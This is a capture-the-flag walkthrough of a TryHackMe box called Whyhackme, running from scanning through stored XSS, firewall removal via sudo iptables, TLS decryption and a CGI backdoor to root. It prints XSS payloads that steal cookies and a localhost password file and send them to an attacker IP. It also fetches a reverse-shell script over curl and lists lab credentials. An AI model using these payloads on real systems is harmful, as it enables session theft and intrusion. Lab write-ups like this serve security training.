# Whyhackme
![1](1.png)

---

# solution
There is not much info to begin with. So first nmap.

## nmap
```sh]$nmap -p- -A -v 10.49.134.191
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-12 10:54 IST
Host is up (0.040s latency).
Not shown: 65531 closed tcp ports (conn-refused)
PORT      STATE    SERVICE VERSION
21/tcp    open     ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 0        0             318 Mar 14  2023 update.txt
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 192.168.169.31
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp    open     ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.9 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 47:71:2b:90:7d:89:b8:e9:b4:6a:76:c1:50:49:43:cf (RSA)
|   256 cb:29:97:dc:fd:85:d9:ea:f8:84:98:0b:66:10:5e:6f (ECDSA)
|_  256 12:3f:38:92:a7:ba:7f:da:a7:18:4f:0d:ff:56:c1:1f (ED25519)
80/tcp    open     http    Apache httpd 2.4.41 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Welcome!!
41312/tcp filtered unknown
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

NSE: Script Post-scanning.
Initiating NSE at 10:55
Completed NSE at 10:55, 0.00s elapsed
Initiating NSE at 10:55
Completed NSE at 10:55, 0.00s elapsed
Initiating NSE at 10:55
Completed NSE at 10:55, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 28.71 seconds]
```



## ftp - port 22
And check ftp first and download `update.txt`.
![2](2.png)

and we got creds details.
```sh
Hey I just removed the old user mike because that account was compromised and for any of you who wants the creds of new account visit 127.0.0.1/dir/pass.txt and don't worry this file is only accessible by localhost(127.0.0.1), so nobody else can view it except me or people with access to the common account. 
- admin
```

### nikto
```
$nikto -url http://10.49.134.191
- Nikto v2.6.0
---------------------------------------------------------------------------
+ Target IP:          10.49.134.191
+ Target Hostname:    10.49.134.191
+ Target Port:        80
+ Platform:           Unknown
+ Start Time:         2026-08-12 10:55:14 (GMT5.5)
---------------------------------------------------------------------------
+ Server: Apache/2.4.41 (Ubuntu)
+ ERROR: Failed to check for updates: 403
+ No CGI Directories found (use '-C all' to force check all possible dirs). CGI tests skipped.
+ [013587] /: Suggested security header missing: x-content-type-options. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options
+ [013587] /: Suggested security header missing: strict-transport-security. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Strict-Transport-Security
+ [013587] /: Suggested security header missing: content-security-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
+ [013587] /: Suggested security header missing: referrer-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Referrer-Policy
+ [013587] /: Suggested security header missing: permissions-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Permissions-Policy
+ [600050] Apache/2.4.41 appears to be outdated (current is at least 2.4.66).
+ [999967] /: Web Server returns a valid response with junk HTTP methods which may cause false positives.
+ [000997] /config.php: PHP Config file may contain database IDs and passwords.
+ [006333] /login.php: Admin login page/section found.
+ [007342] /: X-Frame-Options header is deprecated and was replaced with the Content-Security-Policy HTTP header with the frame-ancestors directive. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Frame-Options
+ [007352] /: The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type. See: https://www.netsparker.com/web-vulnerability-scanner/vulnerabilities/missing-content-type-header/
+ 8236 requests: 16 errors and 11 items reported on the remote host
+ End Time:           2026-08-12 11:06:09 (GMT5.5) (655 seconds)
---------------------------------------------------------------------------
```

### dirsearch
```
$dirsearch -u http://whyhackme.thm -e *

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: 1.png | HTTP method: GET | Threads: 25 | Wordlist size: 9481

Output File: /home/mayomacam/Documents/tryhackme/whyhackme/reports/http_whyhackme.thm/_26-08-12_11-24-09.txt

Target: http://whyhackme.thm/

[11:24:09] Starting: 
[11:24:12] 403 -  278B  - /.ht_wsr.txt
[11:24:12] 403 -  278B  - /.htaccess.bak1
[11:24:12] 403 -  278B  - /.htaccess.orig
[11:24:12] 403 -  278B  - /.htaccess.sample
[11:24:12] 403 -  278B  - /.htaccess.save
[11:24:12] 403 -  278B  - /.htaccess_extra
[11:24:12] 403 -  278B  - /.htaccess_orig
[11:24:12] 403 -  278B  - /.htaccess_sc
[11:24:12] 403 -  278B  - /.htaccessOLD2
[11:24:12] 403 -  278B  - /.htaccessBAK
[11:24:12] 403 -  278B  - /.htaccessOLD
[11:24:12] 403 -  278B  - /.htm
[11:24:12] 403 -  278B  - /.html
[11:24:12] 403 -  278B  - /.httr-oauth
[11:24:12] 403 -  278B  - /.htpasswds
[11:24:12] 403 -  278B  - /.htpasswd_test
[11:24:13] 403 -  278B  - /.php
[11:24:20] 200 -  483B  - /assets/
[11:24:20] 301 -  315B  - /assets  ->  http://whyhackme.thm/assets/
[11:24:22] 403 -  278B  - /cgi-bin/awstats.pl
[11:24:22] 403 -  278B  - /cgi-bin/awstats/
[11:24:22] 403 -  278B  - /cgi-bin/htimage.exe?2,2
[11:24:22] 403 -  278B  - /cgi-bin/a1stats/a1disp.cgi
[11:24:22] 403 -  278B  - /cgi-bin/
[11:24:22] 403 -  278B  - /cgi-bin/login.cgi
[11:24:22] 403 -  278B  - /cgi-bin/login.php
[11:24:22] 403 -  278B  - /cgi-bin/index.html
[11:24:22] 403 -  278B  - /cgi-bin/htmlscript
[11:24:22] 403 -  278B  - /cgi-bin/imagemap.exe?2,2
[11:24:22] 403 -  278B  - /cgi-bin/mt-xmlrpc.cgi
[11:24:22] 403 -  278B  - /cgi-bin/login
[11:24:22] 403 -  278B  - /cgi-bin/mt.cgi
[11:24:22] 403 -  278B  - /cgi-bin/mt/mt-xmlrpc.cgi
[11:24:22] 403 -  278B  - /cgi-bin/mt7/mt-xmlrpc.cgi
[11:24:22] 403 -  278B  - /cgi-bin/mt/mt.cgi
[11:24:22] 403 -  278B  - /cgi-bin/php.ini
[11:24:22] 403 -  278B  - /cgi-bin/printenv
[11:24:22] 403 -  278B  - /cgi-bin/test.cgi
[11:24:22] 403 -  278B  - /cgi-bin/printenv.pl
[11:24:22] 403 -  278B  - /cgi-bin/test-cgi
[11:24:22] 403 -  278B  - /cgi-bin/ViewLog.asp
[11:24:22] 403 -  278B  - /cgi-bin/mt7/mt.cgi
[11:24:23] 200 -    0B  - /config.php
[11:24:25] 403 -  278B  - /dir
[11:24:33] 200 -  282B  - /login.php
[11:24:40] 200 -  374B  - /register.php
[11:24:41] 403 -  278B  - /server-status
[11:24:41] 403 -  278B  - /server-status/

Task Completed
```

### port 80
![3](3.png)

Then check blog.php
![4](4.png)

Here found login page.
![5](5.png)

Next, register page.
![6](6.png)

And create new user `mayomacam:1234`
And using new creds logged in,
![7](7.png)

and we can post comments
![8](8.png)

so test with `<script>alert(!)</script>`, it just shown in comment.
![9](9.png)

why we we want to exploit it because of admin comment he is seeing those comments, so we need admin cookies.
Before that i check apache2 version for exploits and found it is affected by  `CVE-2020-1927`.
So this is redirect related exploit which let access internal sites.
So using dirsearch result, i tried with `/assets`.
![10](10.png)

So for this we will capture request and manually change locations to test that 301 redirect.
But didn't worked, so next checked `CVE-2022-22720`.
![11](11.png)

and this request smuggling worked.
But failed.

So i went back to exploit that blog and comment page.
Like previously nothing worked, so i check extra carefully this time and i found what i missed.
![12](12.png)

This username is auto taken by php, not inserted by me.
So let's test that too, anyway normal comments didn't successfully escaped.
![13](13.png)

and we got alert with `xxs`
![14](14.png)

so next, start a python http server.
And
```
<script>document.cookie; fetch('http://192.168.169.31:3000/XSS?c=' + encodeURIComponent(document.cookie));</script>

<script>
fetch('http://localhost/dir/pass.txt')
  .then(r => r.text())
  .then(data => {
    fetch('http://192.168.169.31:3000/?data=' +
          encodeURIComponent('LAB_TEST:' + data));
  });
</script>

```
![15](15.png)

And also made a comment.
![16](16.png)

```
<script>const xhr = new XMLHttpRequest(); xhr.open('GET', 'http://localhost/dir/pass.txt'); xhr.onload = () => {if (xhr.status >= 200 && xhr.status < 300) {const data = xhr.responseText; const send = new XMLHttpRequest(); send.open('GET', 'http://192.168.169.31:3000/?data=' + encodeURIComponent('LAB_TEST:' + data)); send.send();}};xhr.send();</script>

<script>const xhr = new XMLHttpRequest();xhr.open('POST', 'http://192.168.169.31:3000/cookie');xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');xhr.send('cookie: PHPSESSID=' + encodeURIComponent(await cookieStore.get('PHPSESSID')));</script>
```

i trying send payload a js directly but this didnt work as i am not getting any cookies. So i change ways to adding js file for exec.
So created `payload.js`.

```
<script src="http://192.168.169.31:3001/payload.js"></script>


const get = new XMLHttpRequest();
get.open('GET', 'http://127.0.0.1/dir/pass.txt');

get.onload = () => {
  if (get.status === 200) {
    const post = new XMLHttpRequest();
    post.open('POST', 'http://192.168.169.31:3000/cookie');
    post.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    post.send('data=' + encodeURIComponent(get.responseText));
  }
};

get.send();
```

And got password.
![17](17.png)

```
jack:WhyIsMyPasswordSoStrongIDK
```


And got user `jack`.

## jack
![18](18.png)

and got more cred.
```
jack@ubuntu:/var/www/html$ cat config.php 
<?php
$servername = "localhost";
$username = "root";
$password = "MysqlPasswordIsPrettyStrong";
$dbname = "commentDB";
?>
```

While 
```
jack@ubuntu:/var/www/html$ sudo -l
Matching Defaults entries for jack on ubuntu:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jack may run the following commands on ubuntu:
    (ALL : ALL) /usr/sbin/iptables
```

and also got,
![19](19.png)

and download pcap file,
![20](20.png)

Next, 
## port 41312
We got this in nmap scan as wasn't able to do anything, but now, it's clear, there is serivce on that port.
```sh
ack@ubuntu:/var/www/html/dir$ sudo iptables -L
[sudo] password for jack: 
Chain INPUT (policy ACCEPT)
target     prot opt source               destination         
DROP       tcp  --  anywhere             anywhere             tcp dpt:41312
ACCEPT     all  --  anywhere             anywhere            
ACCEPT     all  --  anywhere             anywhere             ctstate NEW,RELATED,ESTABLISHED
ACCEPT     tcp  --  anywhere             anywhere             tcp dpt:ssh
ACCEPT     tcp  --  anywhere             anywhere             tcp dpt:http
ACCEPT     icmp --  anywhere             anywhere             icmp echo-request
ACCEPT     icmp --  anywhere             anywhere             icmp echo-reply
DROP       all  --  anywhere             anywhere            

Chain FORWARD (policy ACCEPT)
target     prot opt source               destination         

Chain OUTPUT (policy ACCEPT)
target     prot opt source               destination         
ACCEPT     all  --  anywhere             anywhere
```
As pcap file didnt have much, and all are encrypted.


### check database
![21](21.png)

but only admin, other not got other things.

### apache config file
```
rwxrwxrwx 1 root root 35 Mar 14  2023 /etc/apache2/sites-enabled/000-default.conf -> ../sites-available/000-default.conf
<VirtualHost *:80>
	ServerAdmin webmaster@localhost
	DocumentRoot /var/www/html
	ScriptAlias "/cgi-bin/" "/usr/local/apache2/cgi-bin/"
	ErrorLog /dev/null
</VirtualHost>
Listen 41312
<VirtualHost *:41312>
        ServerName www.example.com
        ServerAdmin webmaster@localhost
        ErrorLog /dev/null
	SSLEngine on
        SSLCipherSuite AES256-SHA
        SSLProtocol -all +TLSv1.2
        SSLCertificateFile /etc/apache2/certs/apache-certificate.crt
        SSLCertificateKeyFile /etc/apache2/certs/apache.key
	ScriptAlias /cgi-bin/ /usr/lib/cgi-bin/
	AddHandler cgi-script .cgi .py .pl
	DocumentRoot /usr/lib/cgi-bin/
	<Directory "/usr/lib/cgi-bin">
		AllowOverride All 
		Options +ExecCGI -Multiviews +SymLinksIfOwnerMatch
		Order allow,deny
		Allow from all
	</Directory>
</VirtualHost>
```

With this info we find more about that port.
Also that port has ssl enabled, And we got location of cert key, add download it and upload it into wireshark for data decode.
![22](22.png)

And was able to decode tls data. And got details about reverse shell.
![23](23.png)

Next, let's remove iptables restriction first,
```
sudo /usr/sbin/iptables -L --line-numbers

sudo /usr/sbin/iptables -D 1

sudo /usr/sbin/iptables -I INPUT -p tcp --dport 41312 -j ACCEPT
```
![24](24.png)

## root
Next, check port 41312,
![25](25.png)

This is https site, so
![26](26.png)

and visited link `/cgi-bin/5UP3r53Cr37.py?key=48pfPHUrj4pmHzrC&iv=VZukhsCo8TlTXORN&cmd=ls%20-al` from pcap file.
![27](27.png)

bash reverse shell didnt worked so. Next, 
```
curl 192.168.169.31:3000/rev.php -o ./rev.php
```

and tried different shells from : https://www.revshells.com/
and got revershell with `busybox`.
![29](29.png)

And some check i found that we can run any command as root,
![28](28.png)

So as root change root password to get root shell.







Binary
Pkexec binary found at: /usr/bin/pkexec
Pkexec binary has SUID bit set!
-rwsr-xr-x 1 root root 31032 Feb 21  2022 /usr/bin/pkexec
pkexec version 0.105




